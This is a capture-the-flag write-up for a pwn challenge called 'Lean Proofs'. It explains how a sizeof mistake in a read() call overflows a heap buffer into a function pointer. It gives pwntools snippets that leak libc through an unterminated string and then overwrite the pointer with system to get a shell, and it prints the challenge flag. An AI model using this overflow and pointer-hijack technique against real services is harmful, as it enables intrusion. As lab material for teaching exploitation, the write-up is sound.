# Lean Proofs Writeup

## Overview

The service is a "proof machine" that, each round, reads two operands, a proof
method, and a lemma string, then prints them back and calls the chosen proof
function on the lemma. We get `proof`, its source `proof.c`, and the deployment
`libc`/`ld`. The bug is a one-line size mistake in how the lemma is read, which
lets us both leak libc and hijack a function pointer for a shell.

## The vulnerability

Everything lives in one heap struct:

```c
struct vtable {
  char lemma[0x200];
  unsigned long long left_operand;
  unsigned long long right_operand;
  int (*proof)(const char*);
};
```

The lemma is only `0x200` bytes, but the read uses the size of the whole struct:

```c
read(0, a->lemma, sizeof(*a));   // sizeof(*a) == 0x218, not 0x200
```

So a lemma longer than `0x200` bytes spills past the buffer into
`left_operand`, `right_operand`, and finally the `proof` function pointer at
offset `0x210`. The proof options map to a table:

```c
int (*proofs[4])(const char*) = {
  proof_by_intimidation, proof_by_confusion, proof_by_invigilation, puts
};
```

Option 4 ("debug") sets `a->proof = puts`, and after reading the lemma the
program does `printf("YOUR LEMMA: %s\n", a->lemma)` followed by
`a->proof(a->lemma)`.

## Leaking libc

Pick option 4 so the `proof` pointer holds the real address of `puts`. Set both
operands to known non-zero bytes, then send a lemma of exactly `0x200` bytes
with no null terminator. The `%s` print of the lemma runs straight off the end
of the buffer and keeps going through the operands into the `proof` pointer, so
the output is our `0x200` bytes, the two operand markers, and then the raw
address of `puts`:

```python
sa(p64(0x4242424242424242))  # left_operand marker
sa(p64(0x4343434343434343))  # right_operand marker  -> prints as "CCCCCCCC"
sla(b"4")  # proof = puts
sa(b"A" * 0x200)  # exactly fills lemma, no null byte
p.recvuntil(b"CCCCCCCC")
leak = int.from_bytes(p.recv(6)[::-1])
libc.address = leak - libc.sym["puts"]
```

## Getting a shell

The loop runs again. This time overflow the lemma fully: start it with
`/bin/sh\0`, pad out to offset `0x210`, and overwrite `proof` with
`system`. When the program calls `a->proof(a->lemma)` it runs
`system("/bin/sh")`:

```python
payload = b"/bin/sh\x00"
payload += (0x210 - len(payload)) * b"A"
payload += p64(libc.sym["system"])
sa(payload)
```

Then `cat flag.txt` on the shell.

## Flag

```text
CYBLTZ2026{2b0c52a2c9d9136c46de9217e44b4633928b8cf9}
```

## Solve script

`sol/solve.py` is the full pwntools exploit (point `remote(...)` at the
instance). It leaks `puts`, rebases libc, and overwrites the proof pointer with
`system` to pop a shell.
